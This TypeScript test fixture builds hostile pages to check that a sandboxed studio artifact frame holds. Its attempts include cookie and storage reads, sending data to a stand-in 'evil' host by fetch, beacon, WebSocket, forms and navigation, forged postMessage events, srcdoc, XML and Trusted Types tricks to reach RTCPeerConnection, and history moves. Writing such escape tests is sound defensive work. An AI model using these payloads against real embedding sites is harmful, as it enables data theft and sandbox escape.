/**
 * The hostile artifact of studio-frame-browser.test.ts: one page that tries every way out it can without leaving itself. `evil` is the
 * attacker's address, `home` the console's. What each attempt saw ends up in `window.finished` (refused:<error> or ok:<value>).
 */
export function hostilePage(evil:string,home:string):string{
 return `<body><div id="out"></div><script>
const evil=${JSON.stringify(evil)},home=${JSON.stringify(home)},results={};
const attempt=async(name,work)=>{
 try{const value=await Promise.race([work(),new Promise(done=>setTimeout(()=>done('timeout'),1500))]);results[name]='ok:'+String(value).slice(0,80);}
 catch(error){results[name]='refused:'+error.name;}
};
const element=(tag,fields)=>Object.assign(document.createElement(tag),fields);
const add=(tag,fields)=>{const item=element(tag,fields);document.body.append(item);return item;};
const loads=(tag,fields)=>new Promise((done,fail)=>add(tag,{...fields,onload:()=>done('loaded'),onerror:()=>fail(new Error('blocked'))}));
const opens=(target,failure)=>new Promise((done,fail)=>{target.onopen=()=>done('open');target.onerror=()=>fail(new Error(failure));});
(async()=>{
 await attempt('cookie',()=>{const read=document.cookie;document.cookie='hostile=1';document.cookie='hostile=1;path=/';return read+document.cookie;});
 await attempt('localStorage',()=>localStorage.length);
 await attempt('indexedDB',()=>new Promise((done,fail)=>{const r=indexedDB.open('x');r.onsuccess=()=>done('open');r.onerror=()=>fail(r.error);}));
 await attempt('parentDocument',()=>parent.document.title);
 await attempt('topDocument',()=>top.document.title);
 await attempt('topVariable',()=>top.log.length);
 await attempt('frameElement',()=>frameElement.id);
 await attempt('fetchApi',()=>fetch(home+'/api/secret').then(r=>r.text()));
 await attempt('fetchRelative',()=>fetch('/api/secret').then(r=>r.text()));
 await attempt('fetchNoCors',()=>fetch(evil+'/no-cors',{mode:'no-cors'}));
 await attempt('xhr',()=>new Promise((done,fail)=>{const r=new XMLHttpRequest();r.open('POST',home+'/api/secret');r.withCredentials=true;r.onload=()=>done(r.responseText);r.onerror=()=>fail(new Error('blocked'));r.send('x');}));
 await attempt('websocket',()=>opens(new WebSocket(evil.replace('http','ws')+'/ws'),'blocked'));
 await attempt('eventsource',()=>opens(new EventSource(evil+'/es'),'blocked'));
 await attempt('image',()=>loads('img',{src:evil+'/image.png'}));
 await attempt('script',()=>loads('script',{src:evil+'/s.js'}));
 await attempt('stylesheet',()=>loads('link',{rel:'stylesheet',href:evil+'/s.css'}));
 await attempt('module',()=>import(evil+'/m.js'));
 await attempt('serviceWorker',()=>navigator.serviceWorker.register('/sw.js'));
 await attempt('popup',()=>{const w=open(evil+'/popup');if(!w)throw new Error('blocked');return 'opened';});
 await attempt('worker',()=>new Promise((done,fail)=>{
  const w=new Worker(URL.createObjectURL(new Blob(['fetch("'+evil+'/worker").then(()=>postMessage("reached"),()=>postMessage("refused"))'])));
  w.onmessage=event=>event.data==='refused'?fail(new Error('blocked')):done(event.data);w.onerror=()=>fail(new Error('blocked'));
 }));
 const blank=add('iframe',{});
 await attempt('blankFrame',()=>blank.contentWindow.fetch(evil+'/blank').then(r=>r.status));
 navigator.sendBeacon(evil+'/beacon','x');
 add('link',{rel:'prefetch',href:evil+'/prefetch'});add('link',{rel:'preload',as:'image',href:evil+'/preload'});
 add('video',{src:evil+'/video'});add('object',{data:evil+'/object'});add('embed',{src:evil+'/embed'});
 add('style',{textContent:'@import url('+evil+'/import.css);@font-face{font-family:e;src:url('+evil+'/font)}#out{font-family:e;background:url('+evil+'/bg)}'});
 add('iframe',{src:evil+'/nested'});add('iframe',{src:home+'/api/secret'});
 try{add('iframe',{srcdoc:'<script>fetch("'+evil+'/srcdoc").catch(()=>{});new Image().src="'+evil+'/srcdoc-image";try{top.location="'+evil+'/srcdoc-top"}catch{}<\\/script>'});}catch{}
 for(const target of ['_blank','_top','_parent']){
  const link=add('a',{href:evil+'/link'+target,target,textContent:'x'});
  link.addEventListener('click',event=>event.stopPropagation());link.click();
  const form=add('form',{action:target==='_top'?home+'/api/studio/artifacts':evil+'/form'+target,method:'post',target});
  form.append(element('input',{name:'a',value:'b'}));
  try{form.submit();}catch{}
 }
 add('a',{href:'data:text/plain,x',download:'x.txt',textContent:'x'}).click();
 try{alert('hostile');}catch{}
 const ways=[()=>{top.location=evil+'/top';},()=>{top.location.href=evil+'/top-href';},()=>{parent.location=evil+'/parent';},()=>top.location.replace(evil+'/top-replace'),()=>top.close(),()=>parent.close(),()=>history.back()];
 for(const way of ways)try{way();}catch{}
 // Forged messages, to the console directly and to the shell between them.
 const picked={selection:{text:'forged',tag:'p',selector:'p'},rect:{x:0,y:0,width:1,height:1}};
 for(const to of [parent,top]){
  to.postMessage({channel:'agentos.studio',v:1,nonce:'attacker-nonce-0000000',type:'picked',...picked},'*');
  to.postMessage({channel:'agentos.studio',v:1,nonce:'attacker-nonce-0000000',type:'init'},'*');
  to.postMessage({studio:1,t:'picked',...picked},'*');
 }
 await new Promise(done=>setTimeout(done,500));
 window.finished=results;
})();
</script>`;
}

/** One line each: a page that leaves itself to carry data out. EVIL and HOME are in scope. */
export const leavingPages:readonly (readonly [name:string,code:string])[]=[
 ['location','location=EVIL+"/self?"+document.title'],
 ['location.replace','location.replace(EVIL+"/self")'],
 ['window.open _self','open(EVIL+"/self","_self")'],
 ['meta refresh','const m=document.createElement("meta");m.httpEquiv="refresh";m.content="0;url="+EVIL+"/self";document.head.append(m)'],
 ['a link','const a=document.createElement("a");a.href=EVIL+"/self";document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()'],
 ['a form','const f=document.createElement("form");f.action=EVIL+"/self";document.body.append(f);f.submit()'],
 ['the console API','location=HOME+"/api/secret"'],
 ['a data: page','location="data:text/html,<script>fetch(\'"+EVIL+"/data\')<\\/script>"'],
 ['a blob: page','location=URL.createObjectURL(new Blob(["<script>new Image().src=\'"+EVIL+"/blob\'<\\/script>"],{type:"text/html"}))'],
 ['a javascript: page','location="javascript:\\"<img src="+EVIL+"/js>\\""'],
 ['a rewritten page','document.open();document.write("<img src="+EVIL+"/written><script>fetch(\'"+EVIL+"/written-fetch\')<\\/script>");document.close()'],
];
export const leavingPage=(evil:string,home:string,code:string)=>'<title>private</title><body><script>const EVIL='+JSON.stringify(evil)+',HOME='+JSON.stringify(home)+';'+code+'</script>';

/**
 * Ways to a window that still has RTCPeerConnection, from inside the artifact. RTC is code that sends a STUN packet; FRAMED the same as an
 * HTML document; `frame` a new iframe element.
 */
export const rtcWays:readonly (readonly [name:string,code:string])[]=[
 ['directly','eval0(RTC)'],
 ['srcdoc','frame.srcdoc=FRAMED;document.body.append(frame)'],
 ['setAttribute','frame.setAttribute("srcdoc",FRAMED);document.body.append(frame)'],
 ['an attribute node','const a=document.createAttribute("srcdoc");a.value=FRAMED;frame.setAttributeNode(a);document.body.append(frame)'],
 ['an attribute filled in later','const a=document.createAttribute("srcdoc");try{frame.setAttributeNode(a);}catch{}document.body.append(frame);a.value=FRAMED'],
 ['another document','const d=document.implementation.createHTMLDocument("");const f=d.createElement("iframe");f.srcdoc=FRAMED;document.body.append(f)'],
 ['another document, setAttribute','const d=document.implementation.createHTMLDocument("");const f=d.createElement("iframe");f.setAttribute("srcdoc",FRAMED);document.body.append(document.adoptNode(f))'],
 ['the document of a template','const t=document.createElement("template");const f=t.content.ownerDocument.createElement("iframe");f.srcdoc=FRAMED;document.body.append(f)'],
 ['innerHTML in another document','const d=document.implementation.createHTMLDocument("");d.body.innerHTML=TAG;document.body.append(d.body.firstChild)'],
 ['innerHTML','document.body.innerHTML=TAG'],
 ['insertAdjacentHTML','document.body.insertAdjacentHTML("beforeend",TAG)'],
 ['setHTMLUnsafe with a shadow root','const d=document.createElement("div");document.body.append(d);d.setHTMLUnsafe("<p><template shadowrootmode=closed>"+TAG+"</template></p>")'],
 ['a template','const t=document.createElement("template");t.innerHTML=TAG;document.body.append(t.content.cloneNode(true))'],
 ['document.write','document.write(TAG)'],
 ['document.write in pieces','document.write(TAG.slice(0,4));document.write(TAG.slice(4))'],
 ['document.open','document.open();document.write(TAG.slice(0,1));document.write(TAG.slice(1));document.close()'],
 ['an XML document','const d=new DOMParser().parseFromString(XML("h:iframe"),"application/xhtml+xml");document.body.append(d.documentElement)'],
 ['an XML entity','const d=new DOMParser().parseFromString("<!DOCTYPE a [<!ENTITY e \'"+XML("h:&#105;frame").replaceAll("&","&#38;").replaceAll("<","&#60;")+"\'>]><a>&e;</a>","application/xhtml+xml");document.body.append(d.documentElement.firstChild)'],
 ['XSLT','const x=new XSLTProcessor()'],
 ['changed prototypes','String.prototype.indexOf=()=>-1;String.prototype.toLowerCase=()=>"";String.prototype.slice=()=>"";String.prototype.replace=function(){return this};RegExp.prototype.exec=()=>null;Reflect.apply=()=>-1;document.body.innerHTML=TAG'],
 ['a policy of its own','const p=trustedTypes.createPolicy("mine",{createHTML:s=>s});frame.srcdoc=p.createHTML(FRAMED);document.body.append(frame)'],
 ['a second default policy','const p=trustedTypes.createPolicy("default",{createHTML:s=>s});frame.srcdoc=p.createHTML(FRAMED);document.body.append(frame)'],
 ['a blank frame','document.body.append(frame);new frame.contentWindow.RTCPeerConnection()'],
 ['a javascript: frame','frame.src="javascript:"+JSON.stringify(FRAMED);document.body.append(frame)'],
 ['a javascript: page','location="javascript:"+JSON.stringify(FRAMED)'],
 ['a javascript: link','const a=document.createElement("a");a.href="javascript:"+JSON.stringify(FRAMED);document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()'],
 ['the markup itself',''],
];
export function rtcCode(stunPort:number):string{
 return `const p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${stunPort}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o));`;
}
export function rtcPage(stunPort:number,code:string):string{
 const rtc=rtcCode(stunPort),literal=(text:string)=>JSON.stringify(text).replaceAll('</','<\\/'),framed='<script>'+rtc+'</script>';
 return `<body><script>const RTC=${literal(rtc)},FRAMED=${literal(framed)},escaped=FRAMED.replaceAll('&','&amp;').replaceAll('<','&lt;').replaceAll('"','&quot;');
const TAG='<ifr'+'ame srcdoc="'+escaped+'"></ifr'+'ame>',XML=name=>'<'+name+' xmlns:h="http://www.w3.org/1999/xhtml" srcdoc="'+escaped+'"/>';
const eval0=code=>{const s=document.createElement('script');s.text=code;document.head.append(s);},frame=document.createElement('iframe');
window.state='ran';try{${code}}catch(error){window.state='refused:'+error.name;}</script>
${code?'':'<iframe srcdoc="'+framed.replaceAll('"','&quot;')+'"></iframe><ifr<script defer src="empty.js"></script>ame srcdoc="'+framed.replaceAll('"','&quot;')+'"></iframe>'}`;
}

/** Ways to move the tab the artifact is shown in along its history (WebKit and Firefox let a sandboxed frame do it). */
export const historyWays:readonly string[]=['history.back()','history.go(-1)','history.forward()','History.prototype.back.call(history)','Object.getPrototypeOf(history).go.call(history,-1)','navigation.back()',
 'navigation.traverseTo(navigation.entries()[0].key)','location="javascript:history.back()"','document.open();document.write("<script>history.back()<\\/script>");document.close()','document.body.innerHTML="<iframe></iframe>";frames[0].history.back()',
 'const a=document.createElement("a");a.href="javascript:history.back()";document.body.append(a);a.addEventListener("click",e=>e.stopPropagation());a.click()'];
export const historyPage=(code:string)=>'<body><script>window.state="ran";setTimeout(()=>{try{'+code.replaceAll('</','<\\/')+'}catch(error){window.state="refused:"+error.name;}},200)</script>';
